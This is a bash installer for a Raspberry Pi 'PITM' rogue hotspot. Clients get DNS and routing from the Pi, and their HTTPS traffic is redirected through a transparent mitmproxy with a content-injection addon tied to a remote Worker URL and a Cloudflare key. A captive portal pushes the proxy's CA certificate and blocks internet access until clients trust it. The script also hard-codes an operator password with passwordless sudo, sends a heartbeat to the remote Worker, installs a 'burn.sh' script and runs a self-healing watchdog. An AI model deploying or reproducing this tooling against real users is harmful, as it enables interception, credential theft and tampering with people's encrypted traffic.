#!/usr/bin/env bash
# PITM Pi — lab deployment with hotspot and transparent proxy
# Config comes from config.env on the boot partition, an existing config.env
# next to this script, or an interactive interview when neither is usable.
# Rock-solid: full systemd dependency graph, netfilter-persistent, interface
# wait, reboot-safe hostname/config, hardened watchdog, ordered bring-up.
set -euo pipefail

RED='\033[0;31m';GRN='\033[0;32m';YLW='\033[1;33m';NC='\033[0m'
info(){ echo -e "${GRN}[+]${NC} $*"; }
warn(){ echo -e "${YLW}[!]${NC} $*"; }
die(){ echo -e "${RED}[x]${NC} $*"; exit 1; }

[[ $EUID -eq 0 ]] || die "Run as root: sudo bash setup.sh"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
INSTALL_DIR="/opt/pitm"
CONF_DIR="/etc/pitm"

mkdir -p "$INSTALL_DIR" "$CONF_DIR" /var/log/pitm /var/www/pitm /etc/dnsmasq.d

# ---------------------------------------------------------------------------
# Operator account + SSH (survive reboot)
# ---------------------------------------------------------------------------
if ! id pitm &>/dev/null; then
  useradd -m -s /bin/bash -G sudo,netdev,adm pitm 2>/dev/null || useradd -m -s /bin/bash -G sudo pitm
fi
echo 'pitm:Phoenix3398!' | chpasswd
echo 'pitm ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/010-pitm
chmod 440 /etc/sudoers.d/010-pitm
systemctl enable ssh 2>/dev/null || systemctl enable sshd 2>/dev/null || true
systemctl start ssh 2>/dev/null || systemctl start sshd 2>/dev/null || true
touch /boot/ssh /boot/firmware/ssh 2>/dev/null || true

# ---------------------------------------------------------------------------
# Operator config
#
# Preferred: put config.env on the boot partition (/boot/firmware/config.env).
# The installer moves it next to this script and uses it.  If there is no boot
# file and no completed config next to this script, the installer asks the
# operator for each value and writes config.env itself.
# ---------------------------------------------------------------------------
BOOT_CONFIG="/boot/firmware/config.env"
SCRIPT_CONFIG="$SCRIPT_DIR/config.env"

# Ask one question.  The answer is stored in the caller's local variable named
# by $1 (bash uses dynamic scope), so callers declare locals and read them
# normally afterwards.
ask() {
  local __name=$1 __prompt=$2 __default=${3-} __required=${4-} __answer
  while :; do
    if [[ -n "$__default" ]]; then
      read -r -p "  ${__prompt} [${__default}]: " __answer \
        || die "No more input — cannot finish the configuration interview"
    else
      read -r -p "  ${__prompt}: " __answer \
        || die "No more input — cannot finish the configuration interview"
    fi
    __answer="${__answer:-$__default}"
    if [[ -z "$__answer" && "$__required" == "required" ]]; then
      warn "  A value is required."
      continue
    fi
    if [[ "$__answer" == *"'"* ]]; then
      warn "  Single quotes are not supported in config values."
      continue
    fi
    printf -v "$__name" '%s' "$__answer"
    return 0
  done
}

# Read one value from an existing config, ignoring template placeholders.
config_default() {
  local file=$1 key=$2 value
  [[ -r "$file" ]] || return 0
  # shellcheck disable=SC1090
  value="$(set +u; source "$file" >/dev/null 2>&1; printf '%s' "${!key:-}")" || return 0
  case "$value" in
    "<"*">") return 0 ;;
  esac
  printf '%s' "$value"
}

# Interview the operator and write a complete config.env.
generate_config() {
  local target=$1
  local tmp="${target}.tmp"
  local wifi_ssid="" wifi_security wifi_pass="" country upstream ap_if
  local worker_url="" cf_api_key="" portal_template tailscale_authkey=""
  local answer

  # Reuse anything already usable in an existing file as the default answer.
  wifi_security="$(config_default "$target" WIFI_SECURITY)"
  country="$(config_default "$target" COUNTRY)"
  upstream="$(config_default "$target" UPSTREAM)"
  ap_if="$(config_default "$target" AP_IF)"
  portal_template="$(config_default "$target" PORTAL_TEMPLATE)"
  [[ "$wifi_security" == "wpa2" || "$wifi_security" == "open" ]] || wifi_security="wpa2"
  [[ "$country" =~ ^[A-Za-z]{2}$ ]] || country="AU"
  [[ -n "$upstream" ]] || upstream="eth0"
  [[ -n "$ap_if" ]] || ap_if="wlan0"
  [[ -n "$portal_template" ]] || portal_template="default"

  echo
  info "No usable config yet — let's create $target"
  echo

  ask wifi_ssid "Hotspot SSID (WiFi network name)" "" required
  if [[ "$wifi_ssid" == *" "* ]]; then
    wifi_ssid="${wifi_ssid// /-}"
    info "Spaces in WIFI_SSID replaced with dashes: $wifi_ssid"
  fi

  # Each loop asks into `answer` and only copies a valid reply into the real
  # variable, so an invalid reply never becomes the next default.
  while :; do
    ask answer "WiFi security (wpa2 or open)" "$wifi_security"
    case "$answer" in
      wpa2|open) wifi_security="$answer"; break ;;
      *) warn "  Only wpa2 or open are supported." ;;
    esac
  done

  if [[ "$wifi_security" == "wpa2" ]]; then
    while :; do
      ask answer "WiFi password (8-63 characters)" "" required
      if (( ${#answer} >= 8 && ${#answer} <= 63 )); then wifi_pass="$answer"; break; fi
      warn "  WIFI_PASS must be 8 to 63 characters for WPA2."
    done
  fi

  while :; do
    ask answer "Two-letter country code for the radio" "$country"
    answer="$(printf '%s' "$answer" | tr '[:lower:]' '[:upper:]')"
    if [[ "$answer" =~ ^[A-Z]{2}$ ]]; then country="$answer"; break; fi
    warn "  Use a two-letter country code such as AU, US or GB."
  done

  ask upstream "Upstream (internet) interface" "$upstream"
  while :; do
    ask answer "Hotspot (access point) interface" "$ap_if"
    if [[ "$answer" != "$upstream" ]]; then ap_if="$answer"; break; fi
    warn "  Hotspot and upstream interfaces must be different."
  done

  while :; do
    ask answer "Worker URL (must start with https://)" "" required
    if [[ "$answer" == https://* && ${#answer} -gt 8 ]]; then worker_url="$answer"; break; fi
    warn "  WORKER_URL must be an https:// address."
  done

  ask cf_api_key "Cloudflare API key" "" required

  while :; do
    ask answer "Portal template" "$portal_template"
    if [[ "$answer" =~ ^[A-Za-z0-9_-]+$ ]]; then portal_template="$answer"; break; fi
    warn "  PORTAL_TEMPLATE may only contain letters, digits, - and _"
  done

  ask tailscale_authkey "Tailscale auth key (blank to skip Tailscale)" ""

  (
    umask 077
    {
      printf '# PITM Pi config — generated by setup.sh on %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)"
      printf '# If spaces are in WIFI_SSID they are replaced with dashes so it is usable and does not error\n'
      printf "WIFI_SSID='%s'\n" "$wifi_ssid"
      printf '# only options are wpa2 or open\n'
      printf "WIFI_SECURITY='%s'\n" "$wifi_security"
      printf '# only asked for when wpa2 was chosen for WIFI_SECURITY\n'
      printf "WIFI_PASS='%s'\n" "$wifi_pass"
      printf '# country defaults to AU\n'
      printf "COUNTRY='%s'\n" "$country"
      printf '# upstream defaults to eth0\n'
      printf "UPSTREAM='%s'\n" "$upstream"
      printf '# ap_if defaults to wlan0\n'
      printf "AP_IF='%s'\n" "$ap_if"
      printf "WORKER_URL='%s'\n" "$worker_url"
      printf "CF_API_KEY='%s'\n" "$cf_api_key"
      printf '# defaults to default\n'
      printf "PORTAL_TEMPLATE='%s'\n" "$portal_template"
      printf '# if no Tailscale key is given (left blank) Tailscale is skipped entirely\n'
      printf "TAILSCALE_AUTHKEY='%s'\n" "$tailscale_authkey"
    } > "$tmp"
  ) || die "Cannot write $tmp"
  mv -f "$tmp" "$target"
  chmod 600 "$target"
  info "Wrote $target"
}

# A config on the boot partition wins: move it in place, then use it.  Skip
# this when PITM_CONFIG points somewhere explicit (install.sh sets it).
if [[ -z "${PITM_CONFIG:-}" && -f "$BOOT_CONFIG" && ! "$BOOT_CONFIG" -ef "$SCRIPT_CONFIG" ]]; then
  info "Found $BOOT_CONFIG — moving it into $SCRIPT_DIR"
  if [[ -f "$SCRIPT_CONFIG" ]]; then
    cp -p "$SCRIPT_CONFIG" "${SCRIPT_CONFIG}.bak" 2>/dev/null || true
    chmod 600 "${SCRIPT_CONFIG}.bak" 2>/dev/null || true
  fi
  if ! mv -f "$BOOT_CONFIG" "$SCRIPT_CONFIG" 2>/dev/null; then
    cp -f "$BOOT_CONFIG" "$SCRIPT_CONFIG" || die "Cannot copy $BOOT_CONFIG to $SCRIPT_CONFIG"
    warn "Could not remove $BOOT_CONFIG (boot partition read-only?) — using the copy"
  fi
  # Files edited on Windows arrive with CRLF; strip it or every value keeps a
  # stray carriage return.  tr, not sed: BSD and GNU sed disagree about \r.
  (
    umask 077
    tr -d '\r' < "$SCRIPT_CONFIG" > "${SCRIPT_CONFIG}.crlf"
  ) || die "Cannot clean $SCRIPT_CONFIG"
  mv -f "${SCRIPT_CONFIG}.crlf" "$SCRIPT_CONFIG"
  chmod 600 "$SCRIPT_CONFIG"
  info "Using $SCRIPT_CONFIG"
fi

CONFIG_FILE="${PITM_CONFIG:-$SCRIPT_CONFIG}"
needs_answers=0
if [[ ! -f "$CONFIG_FILE" ]]; then
  needs_answers=1
elif grep -qE '<(change-me|your-[a-z-]+)>' "$CONFIG_FILE" 2>/dev/null; then
  # The repo ships a template full of placeholders; treat it as missing.
  needs_answers=1
fi
if (( needs_answers )); then
  generate_config "$CONFIG_FILE"
fi
[[ -r "$CONFIG_FILE" ]] || die "Config file not readable: $CONFIG_FILE"
# shellcheck disable=SC1090
source "$CONFIG_FILE"

# A hotspot name with spaces still works, but the requirement is to normalise
# it so every downstream file (hostapd, systemd, dnsmasq) stays simple.
if [[ -n "${WIFI_SSID:-}" && "$WIFI_SSID" == *" "* ]]; then
  WIFI_SSID="${WIFI_SSID// /-}"
  warn "WIFI_SSID contained spaces — hotspot name is now '$WIFI_SSID'"
fi
TAILSCALE_AUTHKEY="${TAILSCALE_AUTHKEY:-}"

# A boot-partition file that still says <change-me> would fail much later.
case "${WIFI_SSID:-} ${WIFI_PASS:-} ${WORKER_URL:-} ${CF_API_KEY:-} ${TAILSCALE_AUTHKEY:-}" in
  *"<change-me>"*|*"<your-"*)
    die "Config still contains template placeholders — edit $CONFIG_FILE and re-run"
    ;;
esac

: "${WIFI_SSID:?WIFI_SSID is required in the config file}"
WIFI_SECURITY="${WIFI_SECURITY:-wpa2}"
: "${WORKER_URL:?WORKER_URL is required in the config file}"
: "${CF_API_KEY:?CF_API_KEY is required in the config file}"
COUNTRY="${COUNTRY:-AU}"
# People type "au" in hand-edited configs; the generated config is already
# normalised.  The strict check below still rejects anything that is not 2 letters.
COUNTRY="$(printf '%s' "$COUNTRY" | tr '[:lower:]' '[:upper:]')"
UPSTREAM="${UPSTREAM:-eth0}"
AP_IF="${AP_IF:-wlan0}"
PORTAL_TEMPLATE="${PORTAL_TEMPLATE:-default}"
[[ "$AP_IF" != "$UPSTREAM" ]] || die "Hotspot and upstream interfaces must be different"
(( ${#WIFI_SSID} <= 32 )) || die "WIFI_SSID must be at most 32 characters"
case "$WIFI_SECURITY" in
  wpa2)
    : "${WIFI_PASS:?WIFI_PASS is required when WIFI_SECURITY=wpa2}"
    (( ${#WIFI_PASS} >= 8 && ${#WIFI_PASS} <= 63 )) || die "WIFI_PASS must be 8 to 63 characters for WPA2"
    ;;
  open)
    WIFI_PASS=""
    ;;
  *) die "WIFI_SECURITY must be wpa2 or open" ;;
esac
[[ "$COUNTRY" =~ ^[A-Z]{2}$ ]] || die "COUNTRY must be a two-letter uppercase country code"
# Must not start with '-' (would be parsed as an option by ip/iptables)
[[ "$AP_IF" =~ ^[[:alnum:]][[:alnum:]_.:-]*$ && "$UPSTREAM" =~ ^[[:alnum:]][[:alnum:]_.:-]*$ ]] || die "Interface names contain invalid characters"
[[ "$WORKER_URL" == https://* ]] || die "WORKER_URL must use https"
WORKER_URL="${WORKER_URL%/}"

# Stable hostname: reuse the persisted pi-* id, but never re-source the file —
# re-sourcing used to overwrite the fresh WIFI_*/WORKER_URL/CF_API_KEY values
# the operator just edited in config.env.
HOSTNAME=""
if [[ -r "$CONF_DIR/config.env" ]]; then
  persisted="$(grep -m1 '^HOSTNAME=' "$CONF_DIR/config.env" 2>/dev/null || true)"
  persisted="${persisted#HOSTNAME=}"
  persisted="${persisted//\'/}"
  persisted="${persisted//\"/}"
  [[ "$persisted" == pi-* ]] && HOSTNAME="$persisted"
fi
if [[ -n "$HOSTNAME" ]]; then
  info "Reusing existing hostname / Pi ID: $HOSTNAME"
else
  # openssl preferred; fall back to urandom if package not installed yet
  if command -v openssl >/dev/null 2>&1; then
    HOSTNAME="pi-$(openssl rand -hex 4)"
  else
    HOSTNAME="pi-$(head -c 16 /dev/urandom | od -An -tx1 | tr -d ' \n' | head -c 8)"
  fi
  info "Generated hostname / Pi ID: $HOSTNAME"
fi
hostnamectl set-hostname "$HOSTNAME" 2>/dev/null || echo "$HOSTNAME" > /etc/hostname || true
# grep exit 2 = file missing/unreadable — never abort under set -e
if [[ -r /etc/hosts ]]; then
  # Whole-field match: "pi-abc" must not be satisfied by "pi-abcd".
  grep -qE "^[^#]*[[:space:]]${HOSTNAME}([[:space:]]|$)" /etc/hosts 2>/dev/null \
    || echo "127.0.1.1 $HOSTNAME" >> /etc/hosts || true
else
  echo "127.0.1.1 $HOSTNAME" > /etc/hosts || true
fi

# Persist config (atomic). Values are single-quoted: bash `source` and
# systemd's EnvironmentFile both treat single quotes literally, so a WiFi
# password with a space, $, # or backtick can neither break nor execute.
for _v in "$HOSTNAME" "$WIFI_SSID" "$WIFI_PASS" "$WIFI_SECURITY" "$COUNTRY" \
          "$UPSTREAM" "$AP_IF" "$WORKER_URL" "$CF_API_KEY" \
          "$TAILSCALE_AUTHKEY" "$PORTAL_TEMPLATE"; do
  [[ "$_v" != *"'"* && "$_v" != *$'\n'* && "$_v" != *$'\r'* ]] \
    || die "Config value contains a single quote or newline — not supported: ${_v}"
done
unset _v

{
  printf "HOSTNAME='%s'\n"          "$HOSTNAME"
  printf "WIFI_SSID='%s'\n"         "$WIFI_SSID"
  printf "WIFI_PASS='%s'\n"         "$WIFI_PASS"
  printf "WIFI_SECURITY='%s'\n"     "$WIFI_SECURITY"
  printf "COUNTRY='%s'\n"           "$COUNTRY"
  printf "UPSTREAM='%s'\n"          "$UPSTREAM"
  printf "AP_IF='%s'\n"             "$AP_IF"
  printf 'AP_SUBNET=192.168.50\n'
  printf 'AP_IP=192.168.50.1\n'
  printf 'MITM_PORT=8080\n'
  printf 'PORTAL_PORT=8081\n'
  printf 'GATE_TTL=43200\n'
  printf 'PROOF_TTL=180\n'
  printf "WORKER_URL='%s'\n"        "$WORKER_URL"
  printf "CF_API_KEY='%s'\n"        "$CF_API_KEY"
  printf "TAILSCALE_AUTHKEY='%s'\n" "$TAILSCALE_AUTHKEY"
  printf "PORTAL_TEMPLATE='%s'\n"   "$PORTAL_TEMPLATE"
} > "$CONF_DIR/config.env.tmp" || die "Cannot write $CONF_DIR/config.env.tmp"
mv -f "$CONF_DIR/config.env.tmp" "$CONF_DIR/config.env"
chmod 600 "$CONF_DIR/config.env"
# shellcheck disable=SC1090
source "$CONF_DIR/config.env"

# ---------------------------------------------------------------------------
# Packages
# ---------------------------------------------------------------------------
info "Installing packages..."
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq \
  -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold \
  hostapd dnsmasq iptables-persistent netfilter-persistent \
  python3 python3-pip python3-venv nginx curl iptables net-tools rfkill \
  openssl ca-certificates iproute2 procps psmisc

# Stop anything that fights the AP — without taking the uplink away.  On
# Raspberry Pi OS Bookworm NetworkManager *is* the DHCP client for eth0, so
# masking it (the old behaviour) left the box with no WAN, no DNS and no
# Tailscale.
# Repair a box broken by an older version of this script (it masked
# NetworkManager).  Do not *enable* it: on dhcpcd systems that would fight.
systemctl unmask NetworkManager 2>/dev/null || true
if systemctl is-enabled --quiet NetworkManager 2>/dev/null; then
  systemctl start NetworkManager 2>/dev/null || true
fi
systemctl stop wpa_supplicant 2>/dev/null || true
systemctl disable wpa_supplicant 2>/dev/null || true
# Per-interface wpa_supplicant units grab wlan0 and make hostapd fail
while read -r _u _rest; do
  [[ -n "${_u:-}" ]] || continue
  systemctl disable --now "$_u" 2>/dev/null || true
done < <(systemctl list-unit-files 'wpa_supplicant@*.service' --no-legend 2>/dev/null || true)
rfkill unblock wifi 2>/dev/null || true
mkdir -p /etc/iptables /var/lib/pitm /var/lib/pitm/proof

if command -v nmcli >/dev/null 2>&1; then
  # Leave the hotspot interface to hostapd/dnsmasq, keep eth0 on DHCP.
  nmcli device set "$AP_IF" managed no 2>/dev/null || true
fi
if [[ -f /etc/dhcpcd.conf ]]; then
  grep -q "^denyinterfaces $AP_IF" /etc/dhcpcd.conf 2>/dev/null \
    || echo "denyinterfaces $AP_IF" >> /etc/dhcpcd.conf
fi
mkdir -p /etc/systemd/network
# A .link file makes systemd-networkd skip the interface.  A .network file
# that matches it would make networkd *manage* it and fight pitm-ap-network,
# which is the opposite of what the old comment claimed.
cat > "/etc/systemd/network/10-pitm-$AP_IF.link" <<EOF
[Match]
OriginalName=$AP_IF
[Link]
Unmanaged=yes
EOF
rm -f "/etc/systemd/network/10-pitm-$AP_IF.network"

info "Installing mitmproxy via pipx..."
apt-get install -y -qq pipx 2>/dev/null || pip3 install --break-system-packages pipx 2>/dev/null || true
pipx ensurepath 2>/dev/null || true
export PATH="$PATH:/root/.local/bin"
pipx install mitmproxy 2>/dev/null || pip3 install --break-system-packages mitmproxy
MITM_BIN="$(command -v mitmdump || echo /root/.local/bin/mitmdump)"
[[ -x "$MITM_BIN" ]] || MITM_BIN="$(find /root/.local -name mitmdump 2>/dev/null | head -1)"
[[ -x "$MITM_BIN" ]] || die "mitmdump not found or not executable"

info "Installing Python deps for inject addon..."
pip3 install --break-system-packages beautifulsoup4 lxml 2>/dev/null || true

# ---------------------------------------------------------------------------
# Project files into /opt/pitm
# ---------------------------------------------------------------------------
cp -a "$SCRIPT_DIR/inject.py"        "$INSTALL_DIR/inject.py"
cp -a "$SCRIPT_DIR/portal.py"        "$INSTALL_DIR/portal.py"
cp -a "$SCRIPT_DIR/gate_addon.py"    "$INSTALL_DIR/gate_addon.py"
cp -a "$SCRIPT_DIR/heartbeat.py"     "$INSTALL_DIR/heartbeat.py"
cp -a "$SCRIPT_DIR/iptables-pitm.sh" "$INSTALL_DIR/iptables-pitm.sh"
cp -a "$SCRIPT_DIR/ensure-ca.sh"     "$INSTALL_DIR/ensure-ca.sh" 2>/dev/null || true
cp -a "$SCRIPT_DIR/watchdog.sh"      "$INSTALL_DIR/watchdog.sh" 2>/dev/null || true
cp -a "$SCRIPT_DIR/burn.sh"          "$INSTALL_DIR/burn.sh" 2>/dev/null || true
cp -a "$SCRIPT_DIR/portal/."         /var/www/pitm/
chmod +x "$INSTALL_DIR/"*.sh 2>/dev/null || true
chmod 755 "$INSTALL_DIR/"*.py 2>/dev/null || true

# Bake worker / host / key into inject.py.  python, not sed: an API key or URL
# containing '|' or '&' used to corrupt the file silently.
python3 - "$INSTALL_DIR/inject.py" "$WORKER_URL" "$HOSTNAME" "$CF_API_KEY" <<'PY'
import sys
path, worker, host, key = sys.argv[1:5]
with open(path, encoding="utf-8") as fh:
    src = fh.read()
src = src.replace("__WORKER_URL__", worker)
src = src.replace("__HOSTNAME__", host)
src = src.replace("__API_KEY__", key)
with open(path, "w", encoding="utf-8") as fh:
    fh.write(src)
PY
# inject.py now holds the Cloudflare API key — do not leave it world-readable.
chmod 750 "$INSTALL_DIR/inject.py" 2>/dev/null || true

# Generate + publish CA early so portal never 404s
info "Generating mitmproxy CA for captive portal..."
chmod +x "$INSTALL_DIR/ensure-ca.sh"
MITM_BIN="$MITM_BIN" bash "$INSTALL_DIR/ensure-ca.sh" || warn "ensure-ca first pass failed — will retry after mitm start"

# ---------------------------------------------------------------------------
# hostapd
# ---------------------------------------------------------------------------
cat > /etc/hostapd/hostapd.conf <<EOF
interface=$AP_IF
driver=nl80211
ssid=$WIFI_SSID
country_code=$COUNTRY
hw_mode=g
channel=6
ieee80211n=1
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF
if [[ "$WIFI_SECURITY" == "wpa2" ]]; then
  cat >> /etc/hostapd/hostapd.conf <<EOF
wpa=2
wpa_passphrase=$WIFI_PASS
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
EOF
fi
cat > /etc/default/hostapd <<EOF
DAEMON_CONF="/etc/hostapd/hostapd.conf"
EOF
# The file contains the WPA2 passphrase.
chmod 600 /etc/hostapd/hostapd.conf

# ---------------------------------------------------------------------------
# AP interface bring-up (waits for device, survives reboot)
# ---------------------------------------------------------------------------
cat > /etc/systemd/system/pitm-ap-network.service <<EOF
[Unit]
Description=Configure PITM lab hotspot interface
Before=hostapd.service dnsmasq.service pitm-iptables.service
After=network-pre.target
Wants=network-pre.target

[Service]
Type=oneshot
RemainAfterExit=yes
# Retry until the iface exists (handles late USB/SDIO wifi modules after reboot)
ExecStartPre=/bin/bash -c 'for i in \$(seq 1 45); do [[ -e /sys/class/net/$AP_IF ]] && ip link show $AP_IF >/dev/null 2>&1 && exit 0; sleep 1; done; echo "$AP_IF never appeared after 45s"; exit 1'
ExecStart=/usr/sbin/ip link set dev $AP_IF up
ExecStart=/usr/sbin/ip address replace ${AP_IP}/24 dev $AP_IF
# systemd does not run a shell here: "2>/dev/null || true" used to be passed to
# ip as literal arguments and made every stop fail.  "-" ignores the error.
ExecStop=-/usr/sbin/ip address del ${AP_IP}/24 dev $AP_IF

[Install]
WantedBy=multi-user.target
EOF

mkdir -p /etc/systemd/system/hostapd.service.d /etc/systemd/system/dnsmasq.service.d
cat > /etc/systemd/system/hostapd.service.d/pitm-ap.conf <<EOF
[Unit]
Requires=pitm-ap-network.service
After=pitm-ap-network.service
BindsTo=pitm-ap-network.service
EOF
cat > /etc/systemd/system/dnsmasq.service.d/pitm-ap.conf <<EOF
[Unit]
Requires=pitm-ap-network.service
After=pitm-ap-network.service
EOF

# ---------------------------------------------------------------------------
# dnsmasq
# ---------------------------------------------------------------------------
cat > /etc/dnsmasq.d/pitm.conf <<EOF
interface=$AP_IF
bind-dynamic
listen-address=$AP_IP
dhcp-range=${AP_SUBNET}.50,${AP_SUBNET}.200,255.255.255.0,12h
dhcp-authoritative
dhcp-option=3,${AP_IP}
dhcp-option=6,${AP_IP}
server=1.1.1.1
server=8.8.8.8
domain-needed
bogus-priv
no-resolv
log-queries
address=/captive.pitm.local/${AP_IP}
address=/mitm.it/${AP_IP}
# Stable name the portal uses for the CA-trust probe (see gate_addon.py)
address=/portal.pitm.test/${AP_IP}
EOF
dnsmasq --test --conf-file=/etc/dnsmasq.d/pitm.conf

# ---------------------------------------------------------------------------
# nginx portal
# ---------------------------------------------------------------------------
cat > /etc/nginx/sites-available/pitm-portal <<EOF
server {
    listen ${PORTAL_PORT} default_server;
    listen 80 default_server;
    server_name _;
    root /var/www/pitm;
    index index.html;

    location / {
        try_files \$uri \$uri/ /index.html;
    }
    location = /ca.crt {
        alias /var/www/pitm/ca.crt;
        default_type application/x-x509-ca-cert;
        add_header Content-Disposition 'attachment; filename="pitm-ca.crt"';
        add_header Cache-Control "no-store";
    }
    location = /ca.der {
        alias /var/www/pitm/ca.der;
        default_type application/x-x509-ca-cert;
        add_header Content-Disposition 'attachment; filename="pitm-ca.der"';
        add_header Cache-Control "no-store";
    }
    location /activate {
        proxy_pass http://127.0.0.1:8090/activate;
        proxy_set_header X-Real-IP \$remote_addr;
        proxy_set_header X-Forwarded-For \$proxy_add_x_forwarded_for;
    }
    location /status {
        proxy_pass http://127.0.0.1:8090/status;
        proxy_set_header X-Real-IP \$remote_addr;
    }
}
EOF
ln -sf /etc/nginx/sites-available/pitm-portal /etc/nginx/sites-enabled/
rm -f /etc/nginx/sites-enabled/default 2>/dev/null || true

# ---------------------------------------------------------------------------
# sysctl (persistent)
# ---------------------------------------------------------------------------
cat > /etc/sysctl.d/99-pitm.conf <<EOF
net.ipv4.ip_forward=1
net.ipv4.conf.all.forwarding=1
net.ipv4.conf.default.forwarding=1
# Reduce martian logging noise on the AP
net.ipv4.conf.$AP_IF.log_martians=0
EOF
sysctl --system >/dev/null 2>&1 || true
# A single missing key (interface not created yet) makes `sysctl --system`
# return non-zero; never let that abort the install.
if [[ -e "/proc/sys/net/ipv4/conf/$AP_IF" ]]; then
  sysctl -w "net.ipv4.conf.$AP_IF.log_martians=0" >/dev/null 2>&1 || true
fi

# ---------------------------------------------------------------------------
# systemd units — full dependency graph
# ---------------------------------------------------------------------------

# iptables (oneshot + RemainAfterExit + netfilter-persistent backup)
cat > /etc/systemd/system/pitm-iptables.service <<EOF
[Unit]
Description=PITM iptables rules
After=network-online.target pitm-ap-network.service
Wants=network-online.target
Requires=pitm-ap-network.service

[Service]
Type=oneshot
RemainAfterExit=yes
EnvironmentFile=$CONF_DIR/config.env
ExecStart=$INSTALL_DIR/iptables-pitm.sh start
ExecStop=$INSTALL_DIR/iptables-pitm.sh stop
# Persist rules so a cold boot still has them before this unit runs
ExecStartPost=/bin/bash -c 'mkdir -p /etc/iptables; iptables-save > /etc/iptables/rules.v4 2>/dev/null || true; netfilter-persistent save 2>/dev/null || true'

[Install]
WantedBy=multi-user.target
EOF

# mitmproxy
cat > /etc/systemd/system/pitm-mitm.service <<EOF
[Unit]
Description=PITM transparent mitmproxy
After=network-online.target pitm-ap-network.service pitm-iptables.service
Wants=network-online.target
Requires=pitm-ap-network.service pitm-iptables.service
# StartLimit* live in [Unit]; in [Service] systemd ignores them and the unit
# dies for good after 5 quick restarts.
StartLimitIntervalSec=0

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
Environment=HOME=/root
ExecStartPre=/bin/bash -c 'ss -lnt | grep -q ":${MITM_PORT}" && fuser -k ${MITM_PORT}/tcp || true'
ExecStart=$MITM_BIN --mode transparent --showhost --set block_global=false --set confdir=/root/.mitmproxy -s $INSTALL_DIR/inject.py -s $INSTALL_DIR/gate_addon.py -p $MITM_PORT
Restart=always
RestartSec=3
StandardOutput=append:/var/log/pitm/mitm.log
StandardError=append:/var/log/pitm/mitm.log
# Give the process time to bind before considering it failed
TimeoutStartSec=30

[Install]
WantedBy=multi-user.target
EOF

# portal API
cat > /etc/systemd/system/pitm-portal-api.service <<EOF
[Unit]
Description=PITM captive portal API (CA gate)
After=network.target pitm-ap-network.service pitm-iptables.service
Wants=pitm-ap-network.service
# After iptables so restore_all() can rebuild the PITM_GATE/PITM_NAT chains.
Requires=pitm-iptables.service
StartLimitIntervalSec=0

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/portal.py
Restart=always
RestartSec=2
StandardOutput=append:/var/log/pitm/portal-api.log
StandardError=append:/var/log/pitm/portal-api.log

[Install]
WantedBy=multi-user.target
EOF

# heartbeat
cat > /etc/systemd/system/pitm-heartbeat.service <<EOF
[Unit]
Description=PITM Pi heartbeat to Worker
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/usr/bin/python3 $INSTALL_DIR/heartbeat.py
Restart=always
RestartSec=5
StandardOutput=append:/var/log/pitm/heartbeat.log
StandardError=append:/var/log/pitm/heartbeat.log

[Install]
WantedBy=multi-user.target
EOF


# Hardened watchdog (service + timer)
cat > "$INSTALL_DIR/watchdog.sh" <<'WATCHDOG'
#!/usr/bin/env bash
# PITM watchdog — service self-heal, client-gate re-apply, CA publish.
# Runs via pitm-watchdog.timer (OnBootSec + every 1 min).
set -euo pipefail
# Export every config value so child processes (iptables, gateway helpers)
# see the same interface/ports we do.
set -a
# shellcheck disable=SC1091
source /etc/pitm/config.env 2>/dev/null || true
set +a

SERVICES=(pitm-ap-network hostapd dnsmasq nginx pitm-iptables pitm-mitm pitm-portal-api pitm-heartbeat)
LOG=/var/log/pitm/watchdog.log
mkdir -p /var/log/pitm /var/lib/pitm/proof

log(){ echo "$(date -Is) $*" >> "$LOG"; }

AP_IF="${AP_IF:-wlan0}"
AP_IP="${AP_IP:-192.168.50.1}"
MITM_PORT="${MITM_PORT:-8080}"
PORTAL_PORT="${PORTAL_PORT:-8081}"

# Interface must be up with the AP address
addrs="$(ip -4 -o addr show dev "$AP_IF" 2>/dev/null || true)"
if [[ "$addrs" != *"inet $AP_IP/"* ]]; then
  log "AP interface $AP_IF missing $AP_IP — restart pitm-ap-network"
  systemctl restart pitm-ap-network 2>/dev/null || true
  sleep 2
fi

for s in "${SERVICES[@]}"; do
  if ! systemctl is-active --quiet "$s" 2>/dev/null; then
    log "restart $s"
    systemctl restart "$s" 2>/dev/null || log "fail restart $s"
  fi
done

# iptables heal: base redirects must exist
if ! iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 443 -j REDIRECT --to-port "$MITM_PORT" 2>/dev/null; then
  log "heal 443 redirect"
  /opt/pitm/iptables-pitm.sh start || log "heal 443 failed"
fi
if ! iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$PORTAL_PORT" 2>/dev/null; then
  log "heal 80 redirect"
  /opt/pitm/iptables-pitm.sh start || log "heal 80 failed"
fi

# Client gate: rebuild from the persisted grants (also drops expired ones and
# grants whose IP has been reassigned to a different MAC).
if ! iptables -C FORWARD -i "$AP_IF" -j PITM_GATE 2>/dev/null; then
  log "heal client gate"
fi
/opt/pitm/iptables-pitm.sh gate 2>/dev/null || log "gate rebuild failed"

# mitm listening?
listening="$(ss -lntH "sport = :$MITM_PORT" 2>/dev/null || true)"
if [[ -z "$listening" ]]; then
  log "mitm port $MITM_PORT down — restart pitm-mitm"
  systemctl restart pitm-mitm 2>/dev/null || true
fi

# CA files must exist for captive portal downloads
if [[ ! -s /var/www/pitm/ca.crt || ! -s /var/www/pitm/ca.der ]]; then
  log "CA missing — ensure-ca"
  MITM_BIN="$(command -v mitmdump 2>/dev/null || echo /root/.local/bin/mitmdump)" \
    bash /opt/pitm/ensure-ca.sh >>"$LOG" 2>&1 || log "ensure-ca failed"
fi

# Trust proofs are only valid for a couple of minutes; sweep the leftovers.
find /var/lib/pitm/proof -type f -mmin +60 -delete 2>/dev/null || true
WATCHDOG
